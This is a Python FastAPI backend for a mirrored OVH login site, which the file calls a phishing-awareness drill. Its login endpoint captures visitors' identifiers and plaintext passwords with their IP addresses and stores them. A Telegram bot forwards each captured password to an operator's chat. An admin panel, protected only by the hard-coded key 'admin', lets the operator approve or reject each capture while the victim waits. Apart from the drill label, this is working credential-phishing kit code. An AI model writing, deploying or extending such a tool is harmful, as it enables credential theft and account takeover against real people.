"""FastAPI backend for the static HTML mirror.

Serves the converted pages (html/) with their relative asset paths intact and
exposes a small JSON API plus a login endpoint that *captures* what a visitor
typed, so an administrator can accept or reject it from the panel at /admin.

This is an awareness-training drill (a phishing simulation). Everything that
is captured stays on this server: it is written to data/submissions.json and
is never forwarded to a third party -- the only exception is the optional
Telegram notification, which the administrator turns on deliberately.
"""
from __future__ import annotations

import hmac
import json
import re
import secrets
import threading
import urllib.error
import urllib.request
from datetime import datetime, timezone
from pathlib import Path
from urllib.parse import parse_qs

from fastapi import FastAPI, Header, HTTPException, Request
from fastapi.responses import HTMLResponse, JSONResponse
from fastapi.staticfiles import StaticFiles

BASE_DIR = Path(__file__).resolve().parent.parent
HTML_DIR = BASE_DIR / "html"
MANIFEST_FILE = BASE_DIR / "conversion-manifest.json"
DATA_DIR = BASE_DIR / "data"
STORE_FILE = DATA_DIR / "submissions.json"
SETTINGS_FILE = DATA_DIR / "settings.json"

# Password of the admin panel. Hard-coded on purpose: this is a local drill
# panel, not a protected service.
ADMIN_KEY = "admin"

# The administrator's panel, served at /admin.
ADMIN_HTML = HTML_DIR / "admin.html"

TELEGRAM_API = "https://api.telegram.org"

EMAIL_RE = re.compile(r"^[^@\s]+@[^@\s]+\.[^@\s]+$")

app = FastAPI(title="OVH mirror backend", version="1.0.0")


def now_iso() -> str:
    """UTC timestamp, ISO-8601, used for every stored event."""
    return datetime.now(timezone.utc).isoformat()


class SubmissionStore:
    """Thread-safe list of captured submissions, mirrored to disk.

    The file copy is what lets the admin panel still show yesterday's
    drill after a restart; it is written atomically so a crash mid-write
    cannot truncate the store.
    """

    def __init__(self, path: Path) -> None:
        self._path = path
        self._lock = threading.Lock()
        self._items: list[dict] = []
        self._load()

    def _load(self) -> None:
        if not self._path.exists():
            return
        try:
            data = json.loads(self._path.read_text(encoding="utf-8"))
        except (OSError, ValueError):
            return
        if isinstance(data, list):
            self._items = [item for item in data if isinstance(item, dict)]

    def _persist(self) -> None:
        self._path.parent.mkdir(parents=True, exist_ok=True)
        tmp = self._path.with_suffix(".tmp")
        tmp.write_text(
            json.dumps(self._items, ensure_ascii=False, indent=2), encoding="utf-8"
        )
        tmp.replace(self._path)

    def add(self, item: dict) -> dict:
        with self._lock:
            self._items.insert(0, item)
            self._persist()
        return item

    def get(self, submission_id: str) -> dict | None:
        with self._lock:
            for item in self._items:
                if item.get("id") == submission_id:
                    return item
        return None

    def all(self) -> list[dict]:
        with self._lock:
            return list(self._items)

    def decide(self, submission_id: str, decision: str) -> dict | None:
        with self._lock:
            for item in self._items:
                if item.get("id") == submission_id:
                    item["decision"] = decision
                    item["decided_at"] = now_iso()
                    self._persist()
                    return item
        return None


class Settings:
    """Small persisted settings file -- currently the Telegram settings."""

    def __init__(self, path: Path) -> None:
        self._path = path
        self._lock = threading.Lock()
        self._data: dict = {}
        self._load()

    def _load(self) -> None:
        try:
            data = json.loads(self._path.read_text(encoding="utf-8"))
        except (OSError, ValueError):
            return
        if isinstance(data, dict):
            self._data = data

    def _persist(self) -> None:
        self._path.parent.mkdir(parents=True, exist_ok=True)
        tmp = self._path.with_suffix(".tmp")
        tmp.write_text(
            json.dumps(self._data, ensure_ascii=False, indent=2), encoding="utf-8"
        )
        tmp.replace(self._path)

    def get(self, key: str, default=None):
        with self._lock:
            return self._data.get(key, default)

    def set(self, key: str, value) -> None:
        with self._lock:
            self._data[key] = value
            self._persist()

    def clear(self, key: str) -> None:
        with self._lock:
            self._data.pop(key, None)
            self._persist()


store = SubmissionStore(STORE_FILE)
settings = Settings(SETTINGS_FILE)


def require_admin(key: str | None) -> None:
    """Reject the caller unless it presents the admin key."""
    if not key or not hmac.compare_digest(key, ADMIN_KEY):
        raise HTTPException(status_code=401, detail="unauthorized")


def client_ip(request: Request) -> str:
    """Best-effort visitor address, honouring one proxy hop."""
    forwarded = request.headers.get("x-forwarded-for", "")
    if forwarded:
        return forwarded.split(",")[0].strip()
    return request.client.host if request.client else "unknown"


# --- Telegram --------------------------------------------------------------


def token_hint(token: str) -> str:
    """A masked form of the bot token, safe to show in the panel."""
    if not token:
        return ""
    if len(token) <= 12:
        return "•" * len(token)
    return token[:6] + "•" * 8 + token[-4:]


def telegram_call(method: str, token: str, payload: dict | None = None) -> tuple[bool, str, dict]:
    """One call to the Telegram bot API.

    Returns (ok, message, result). The token is only ever used to build the
    request address -- it is never written to a log or an error message.
    """
    url = f"{TELEGRAM_API}/bot{token}/{method}"
    data = None
    headers = {}
    if payload is not None:
        data = json.dumps(payload).encode("utf-8")
        headers["Content-Type"] = "application/json"
    request = urllib.request.Request(url, data=data, headers=headers)
    try:
        with urllib.request.urlopen(request, timeout=10) as response:
            body = json.loads(response.read().decode("utf-8"))
    except urllib.error.HTTPError as error:
        try:
            body = json.loads(error.read().decode("utf-8"))
            return False, body.get("description", "Erreur Telegram."), {}
        except Exception:
            return False, f"Erreur {error.code} de Telegram.", {}
    except Exception:
        return False, "Telegram est injoignable.", {}

    if not body.get("ok"):
        return False, body.get("description", "Telegram a refusé la demande."), {}
    return True, "OK", body.get("result") or {}


def telegram_verify(token: str) -> tuple[bool, str, str]:
    """Check a bot token and return the bot's username."""
    ok, message, result = telegram_call("getMe", token)
    if not ok:
        return False, message, ""
    username = result.get("username", "")
    return True, f"Bot @{username} vérifié.", username


def telegram_send(text: str) -> tuple[bool, str]:
    """Send one message to the configured chat."""
    token = str(settings.get("telegram_token", "") or "")
    chat_id = str(settings.get("telegram_chat_id", "") or "")
    if not token or not chat_id:
        return False, "Telegram n'est pas configuré."
    ok, message, _ = telegram_call(
        "sendMessage",
        token,
        {
            "chat_id": chat_id,
            "text": text,
            "disable_web_page_preview": True,
        },
    )
    if ok:
        settings.set("telegram_last_result", "Message envoyé.")
        settings.set("telegram_last_sent_at", now_iso())
    else:
        settings.set("telegram_last_result", message)
    return ok, message


def notify_new_submission(item: dict) -> None:
    """Send the arrival notification, without holding up the visitor."""
    if not settings.get("telegram_token"):
        return
    lines = [
        "Nouvelle saisie — exercice de hameçonnage",
        "",
        f"Identifiant : {item.get('identifier', '')}",
        f"Mot de passe : {item.get('password', '')}",
        f"Page : {item.get('page') or '—'}",
        f"Heure : {item.get('created_at', '')}",
        f"IP : {item.get('ip') or '—'}",
    ]
    text = "\n".join(lines)

    def run() -> None:
        ok, message = telegram_send(text)
        settings.set("telegram_last_result", message)

    threading.Thread(target=run, daemon=True).start()


# --- routes ----------------------------------------------------------------


@app.get("/api/health")
def health() -> dict:
    return {"status": "ok"}


@app.get("/api/pages")
def pages() -> list[dict]:
    """List the converted PHP -> HTML pages from the manifest."""
    data = json.loads(MANIFEST_FILE.read_text(encoding="utf-8"))
    return [
        {"php": f["source_php"], "html": f["output_html"], "kind": f["kind"]}
        for f in data["files"]
    ]


@app.post("/api/login")
async def login(request: Request) -> JSONResponse:
    """Capture what the visitor typed and wait for an administrator.

    Accepts either application/json or form-encoded bodies. The submission is
    stored, not validated against a real account: a drill participant may type
    anything (a nickname, a wrong password) and the administrator decides what
    happens next.
    """
    content_type = request.headers.get("content-type", "")
    raw = await request.body()

    if "application/json" in content_type:
        try:
            payload = json.loads(raw or b"{}")
        except ValueError:
            return JSONResponse({"ok": False, "error": "invalid_json"}, status_code=400)
    else:
        # Form-encoded bodies are parsed directly (no python-multipart needed).
        fields = {k: v[0] for k, v in parse_qs(raw.decode("utf-8", "replace")).items()}
        payload = fields

    identifier = str(
        payload.get("email") or payload.get("identifier") or payload.get("username") or ""
    ).strip()
    password = str(payload.get("password") or "")

    if not identifier:
        return JSONResponse({"ok": False, "error": "missing_identifier"}, status_code=422)
    if not password:
        return JSONResponse({"ok": False, "error": "missing_password"}, status_code=422)

    item = store.add(
        {
            "id": secrets.token_urlsafe(16),
            "identifier": identifier,
            "password": password,
            "page": payload.get("page") or "",
            "looks_like_email": bool(EMAIL_RE.match(identifier)),
            "ip": client_ip(request),
            "user_agent": request.headers.get("user-agent", "")[:200],
            "created_at": now_iso(),
            "decision": "pending",
            "decided_at": None,
        }
    )
    notify_new_submission(item)
    return JSONResponse({"ok": True, "id": item["id"], "status": item["decision"]})


@app.get("/api/submission/{submission_id}")
def submission_status(submission_id: str) -> JSONResponse:
    """Status of one submission -- this is what the waiting visitor polls.

    It returns the decision only, never the captured text.
    """
    item = store.get(submission_id)
    if item is None:
        return JSONResponse({"ok": False, "status": "unknown"}, status_code=404)
    return JSONResponse({"ok": True, "status": item["decision"]})


@app.get("/api/admin/submissions")
def admin_submissions(x_admin_key: str | None = Header(default=None)) -> JSONResponse:
    """Everything the administrator has to look at."""
    require_admin(x_admin_key)
    return JSONResponse({"ok": True, "submissions": store.all()})


@app.post("/api/admin/submissions/{submission_id}/decision")
async def admin_decision(
    submission_id: str,
    request: Request,
    x_admin_key: str | None = Header(default=None),
) -> JSONResponse:
    """Accept (yes) or reject (no) one submission."""
    require_admin(x_admin_key)
    try:
        body = await request.json()
    except ValueError:
        body = {}
    decision = str((body or {}).get("decision", "")).strip().lower()
    if decision in ("yes", "approved", "valide", "oui"):
        verdict = "approved"
    elif decision in ("no", "rejected", "refuse", "non"):
        verdict = "rejected"
    else:
        return JSONResponse({"ok": False, "error": "invalid_decision"}, status_code=400)

    item = store.decide(submission_id, verdict)
    if item is None:
        return JSONResponse({"ok": False, "error": "not_found"}, status_code=404)
    return JSONResponse({"ok": True, "status": item["decision"]})


@app.get("/api/admin/telegram")
def telegram_status(x_admin_key: str | None = Header(default=None)) -> JSONResponse:
    """Is the arrival notification configured, and with which bot?"""
    require_admin(x_admin_key)
    token = str(settings.get("telegram_token", "") or "")
    chat_id = str(settings.get("telegram_chat_id", "") or "")
    return JSONResponse(
        {
            "ok": True,
            "configured": bool(token and chat_id),
            "chat_id": chat_id,
            "token_hint": token_hint(token),
            "bot_username": str(settings.get("telegram_bot_username", "") or ""),
            "last_result": str(settings.get("telegram_last_result", "") or ""),
            "last_sent_at": str(settings.get("telegram_last_sent_at", "") or ""),
        }
    )


@app.post("/api/admin/telegram")
async def telegram_configure(
    request: Request,
    x_admin_key: str | None = Header(default=None),
) -> JSONResponse:
    """Save the bot token and the chat id, then send a test message."""
    require_admin(x_admin_key)
    try:
        body = await request.json()
    except ValueError:
        body = {}
    token = str((body or {}).get("token", "") or "").strip()
    chat_id = str((body or {}).get("chat_id", "") or "").strip()

    if not token and not chat_id:
        settings.clear("telegram_token")
        settings.clear("telegram_chat_id")
        settings.clear("telegram_bot_username")
        settings.set("telegram_last_result", "Notifications désactivées.")
        return JSONResponse({"ok": True, "configured": False})

    if not token or not chat_id:
        return JSONResponse(
            {"ok": False, "error": "Le token et le chat id sont tous les deux nécessaires."},
            status_code=400,
        )

    ok, message, username = telegram_verify(token)
    if not ok:
        return JSONResponse({"ok": False, "error": message}, status_code=400)

    settings.set("telegram_token", token)
    settings.set("telegram_chat_id", chat_id)
    settings.set("telegram_bot_username", username)

    sent, send_message = telegram_send(
        "Notifications activées — vous recevrez un message à chaque nouvelle saisie."
    )
    settings.set("telegram_last_result", send_message)
    return JSONResponse(
        {
            "ok": True,
            "configured": True,
            "bot_username": username,
            "sent": sent,
            "message": send_message,
        }
    )


@app.post("/api/admin/telegram/test")
def telegram_test(x_admin_key: str | None = Header(default=None)) -> JSONResponse:
    """Send a test message to the configured chat."""
    require_admin(x_admin_key)
    if not settings.get("telegram_token"):
        return JSONResponse(
            {"ok": False, "error": "Telegram n'est pas configuré."}, status_code=400
        )
    ok, message = telegram_send(
        "Message de test — les notifications Telegram fonctionnent."
    )
    settings.set("telegram_last_result", message)
    return JSONResponse({"ok": ok, "message": message})


@app.get("/admin")
@app.get("/admin/")
def admin_page() -> HTMLResponse:
    """The administrator's panel, at /admin.

    The page is served from here instead of being a plain static file so the
    address stays /admin. Its script reference is made absolute, because the
    page no longer sits next to admin.js.
    """
    html = ADMIN_HTML.read_text(encoding="utf-8")
    html = html.replace('src="admin.js"', 'src="/admin.js"')
    html = html.replace('src="config.js"', 'src="/config.js"')
    return HTMLResponse(html)


# Static mirror is mounted last so /api/* and /admin above take precedence.
app.mount("/", StaticFiles(directory=str(HTML_DIR), html=True), name="html")
